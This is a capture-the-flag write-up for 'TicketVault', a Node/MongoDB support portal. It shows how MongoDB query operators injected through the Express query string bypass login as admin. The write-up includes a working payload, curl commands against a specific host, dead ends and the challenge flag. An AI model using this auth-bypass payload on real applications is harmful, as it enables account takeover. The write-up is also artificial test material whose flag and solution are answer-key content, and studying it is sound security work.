# TicketVault

## Category
Web — NoSQL injection (MongoDB operator injection / auth bypass)

## Summary
TicketVault is an Express + MongoDB support portal. Login credentials are built by
`resolveLoginCredentials(req)`, which sanitizes the request **body** but — in the
deployed build — also merges the Express query string, which is parsed by `qs`
(`extended` mode). Because the query parser turns `username[$regex]=…` into a
nested object, Mongo query operators survive into the login query

```js
db.collection('users').findOne({ username, password })
```

Sending `POST /login?username[$regex]=^admin$&password[$ne]=zzz` with an empty
body therefore authenticates as `admin` without knowing the password. The session
stores `req.session.username = "admin"`, and `GET /tickets` returns the admin
inbox, whose "Root cause analysis - incident 2024-03" ticket contains the flag.

## Steps
1. Fetch the login page (`GET /login`) — the target runs behind nginx at
   `144.217.91.111:3001`; the Node app restarts frequently, so every request must
   be retried on nginx `502/503/504`.
2. Confirm normal credentials are validated (`admin/admin` → "Invalid credentials").
3. Confirm body-level operator injection is blocked: `{"password":{"$ne":"x"}}`
   → "Invalid credentials" (the sanitizer handles `req.body`).
4. Use the query string instead:
   ```
   POST /login?username[$regex]=^admin$&password[$ne]=zzz   (empty body)
   ```
   `qs` parses this into `{ username: { $regex: '^admin$' }, password: { $ne: 'zzz' } }`,
   the login `findOne` matches the admin document, and the app replies
   `302 Location: /tickets` with a `connect.sid` session cookie.
5. `GET /tickets` with that cookie shows `Logout (admin)` and the admin's tickets.
   The post-mortem ticket body contains `CTF{a1428a3ae5db7d74d6c6d1eab1c6296f}`.

Dead ends explored (documented for completeness):
- Object-typed `q` on `/tickets/search` crashes the app (`q.trim()`/driver type
  error) — the search filter is owner-scoped and not exploitable.
- `POST /register` accepts object usernames, but the pre-insert `findOne({username})`
  check uses the same operator semantics, so any payload matching the admin ticket
  owner also matches the admin user and is rejected as "already taken".
- Password guessing on `admin` (common passwords, empty password) fails.

## Reproduce
```bash
python3 /home/tong/ctf-repo/Web/TicketVault/solve.py
# or against another instance:
python3 solve.py --host 144.217.91.111 --port 3001
```

Raw one-liner:
```bash
curl -i -c jar -X POST \
  'http://144.217.91.111:3001/login?username%5B%24regex%5D=%5Eadmin%24&password%5B%24ne%5D=zzz'
curl -s -b jar 'http://144.217.91.111:3001/tickets' | grep -o 'CTF{[^}]*}'
```

## Flag
`CTF{a1428a3ae5db7d74d6c6d1eab1c6296f}`
